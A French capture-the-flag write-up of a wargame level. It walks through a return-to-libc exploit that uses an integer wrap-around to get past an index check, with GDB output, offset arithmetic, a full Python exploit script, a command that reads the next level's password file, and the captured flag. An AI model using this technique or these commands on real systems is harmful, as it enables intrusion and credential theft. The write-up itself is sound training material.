### Wil doesn't like to share

## RetToLibC, the Goat ?

Nous avons un exercise avec un terminal qui peut executer 3 commandes, store, read et quit.

```c
    if (strncmp(cmd, "store", 5) == 0) {
        ret = store_number(storage);
    }
    else if (strncmp(cmd, "read", 4) == 0) {
        ret = read_number(storage);
    }
    else if (strncmp(cmd, "quit", 4) == 0) {
        if (canary == *(int *)(__builtin_ia32_rdgsbase32() + 0x14))
            return 0;
        __stack_chk_fail();
    }
```

mais lorque nous essayons de stocker certaine donnees a une addresse precise, nous avons le message suivant

```bash
Input command: store
 Number: 42
 Index: 42
 *** ERROR! ***
   This index is reserved for wil!
 *** ERROR! ***
 Failed to do store command
```

En regardant le code on se rend compte que wil adore avoir un tier de la memoire.

```c
int store_number(int *storage)
{
    printf(" Number: ");
    unsigned int value = get_unum();

    printf(" Index: ");
    unsigned int index = get_unum();

    if ((index % 3 == 0) || (value >> 24 == 0xb7)) {
        puts(" *** ERROR! ***");
        puts("   This index is reserved for wil!");
        puts(" *** ERROR! ***");
        return 1;
    }

    storage[index] = value;
    return 0;
}
```

En plus de ca, le code a des protections en plus, avec un canary qui verifie qu'il n'a pas ete overwrite, et l'environnement
qui est completement set a 0.

```c
    canary = *(int *)(__builtin_ia32_rdgsbase32() + 0x14);
    memset(storage, 0, sizeof(storage));
    for (char **p = argv; *p != NULL; p++)
        memset(*p, 0, strlen(*p));

    for (char **p = envp; *p != NULL; p++)
        memset(*p, 0, strlen(*p));

    //...

    else if (strncmp(cmd, "quit", 4) == 0) {
    if (canary == *(int *)(__builtin_ia32_rdgsbase32() + 0x14))
        return 0;
    __stack_chk_fail();
    }
```

Cela donne un stack qui ressemble a peu pret a ca

```c
    int      ret;
    int      canary;
    char     cmd[20];
    int      storage[100];
```

![alt text](image.png)

Malgre tous ca, le code a une vulnerabilite flagrante, store permet d'ecrire a n'importe quel addresse. Nous pouvons donc potentiellement faire un appel a system, qui n'utilise pas l'env ni ecrase le canary.

Pour cela nous devons savoir ou se trouve l'addresse de retour exactement.
Utilisons GDB pour connaitre la distance entre RET et index[0] de la commande store.

Lancons gdb, avec un break des le debut du programme, avant de push ebp -> si -> x/200xb $esp.

```
            [       EBP         ][     RET        ]
#0xffffd718: 0x00 0x00 0x00 0x00 0x13 0x55 0xe4 0xf7
```

Nous pouvons ensuite mettre un break au call de read par exemple.
on appel store, on ecris 42 a l'index [1] (0 est pour wil !)

```
 0xffffd558:	0x2a	0x00	0x00	0x00	0x00	0x00	0x00	0x00
```

On vois que notre 42 (0x2a) a ete ecris a cette addresse.
Nous pouvons donc faire des maths.

```
0xffffd718 + 4 = 0xffffd71c (il etait en 5eme position de 0xffffd718)
0xffffd71c - 0xffffd558 = 0x1C4 = 452
Il y a 452 bytes de differences, mais un int etant 4 bytes, il faut finir le calcul.
---> 452. 452 / 4 = 113. 113 + 1 = 114 (vu qu'on a fait le calcul avec index1 !)
```

Nous allons donc devoir ecrire a l'index 114 pour ecrire par dessus RET.

Nous pourrions nous amuser a essayer de faire un shellcode dans le buffer de storage, mais cela ferait beaucoup d'ecriture une a une et
nous devrions localiser l'endroit specifique du canary pour ne pas ecrire par dessus.

Une RetToLibC attack semble a priori plus simple, nous allons ecrire system a l'index 114

Trouvons donc nos addresses, nous lancons notre programme, break main, run. puis

```bash
(gdb) print system
$1 = {<text variable, no debug info>} 0xf7e6aed0 <system>
(gdb) print exit
$2 = {<text variable, no debug info>} 0xf7e5eb70 <exit>
(gdb) find &system, +9999999, "/bin/sh"
0xf7f897ec
warning: Unable to access target memory at 0xf7fd3b74, halting search.
1 pattern found.
```

Nous pouvons donc desormais, grave a store, ecrire system(exit, "/bin/sh") sur RET.
Enfin presque ...

## wil doesnt like to share remember.

114 % 3 == 0.

Donc nous ne pouvons pas ecrire sur cette espace memoire, il est a wil.
Il va falloir trouver une faille dans le code.

```c
int store_number(int *storage) //This is an int !
{
    printf(" Number: ");
    unsigned int value = get_unum();

    printf(" Index: ");
    unsigned int index = get_unum();

    if ((index % 3 == 0) || (value >> 24 == 0xb7)) {
        puts(" *** ERROR! ***");
        puts("   This index is reserved for wil!");
        puts(" *** ERROR! ***");
        return 1;
    }

    storage[index] = value; //Using the uint here for int pointer dereference.
    return 0;
}
```

Ce qu'il faut bien comprendre, c'est que quand le code C fait

```c
storage[index] = value;
```

Cela correspond a

Storage + (index \* sizeof(storageType)).
Donc si nous avions storage en int ptr (size of 4 bytes) a l'addresse 1000, regarder l'index 10 serait

```
storage[10] == 1000 + (10 * 4) == 1040 -> L'addresse est 1040.
```

Sauf qu'une addresse memoire est une unsigned int, et ne peut pas etre plus grande que 32 bits (sur un systeme 32 bits), si je regardais un index beaucoup trop grand, cela ferait une addition qui depasserait la valeur max d'une unsigned int, et cela ferait un wrap around.
(en Pratique, un index trop grand est Undefined behavior, mais c'est souvent cela qui arrive.)

Pour reprendre notre exemple du dessus, si nous voulions atteindre l'addresse 1040, nous pourrions tout autant faire.

storage[10] == 1000 + (10 \* 4) + 2^32 == 4294967296 + 1040 -> L'addresse wrap around sur 1040.

Tous ca pour dire, qu'il est possible d'utiliser plusieurs index pour atteindre la meme valeur, checker que l'index n'est pas divisible par 3 n'est pas une protection suffisante pour empecher l'ecriture de 3 slot de memoire continues !

Nous voulions donc ecrire sur l'index 114, nous pouvons donc faire la meme logique.

```
114 + (4294967296 / 4) = 114 + 1073741824 = 1073741938
1073741938 % 3 = 1
```

Nous pouvons donc passer 1073741938 pour ecrire a l'index 114 !

Il n'y a aucun besoin de script pour cet exploit, nous pouvons entierement passer par les commandes du programme, mais c'est quand meme plus rapide avec un script.

```python
import sys
import time

system_addr   = "4159090384"  # 0xf7e6aed0
exit_addr     = "4158949232"  # 0xf7e5eb70
binSh_addr    = "4160264172"  # 0xf7f897ec

def writeNSleep(s):
    sys.stdout.write(s)
    sys.stdout.write("\n")
    sys.stdout.flush()
    time.sleep(0.1)

writeNSleep("store")
writeNSleep(system_addr)
writeNSleep("1073741938")

#114 + (0x100000000 / 4) = 114 + 1073741824 = 1073741938
#1073741938 % 3 = 1

writeNSleep("store")
writeNSleep(exit_addr)
writeNSleep("115")

writeNSleep("store")
writeNSleep(binSh_addr)
writeNSleep("116")

for i in range(110, 120):
    writeNSleep("read")
    writeNSleep(str(i))

sys.stdout.write("quit\n")
```

```bash
(python /tmp/script.py; cat) | ./level07
```

```bash
cat /home/users/level08/.pass
```

Flag:

```
7WJ6jFBzrcjEYXudxnM3kdW7n3qyxR6tk2xGrkSC
```
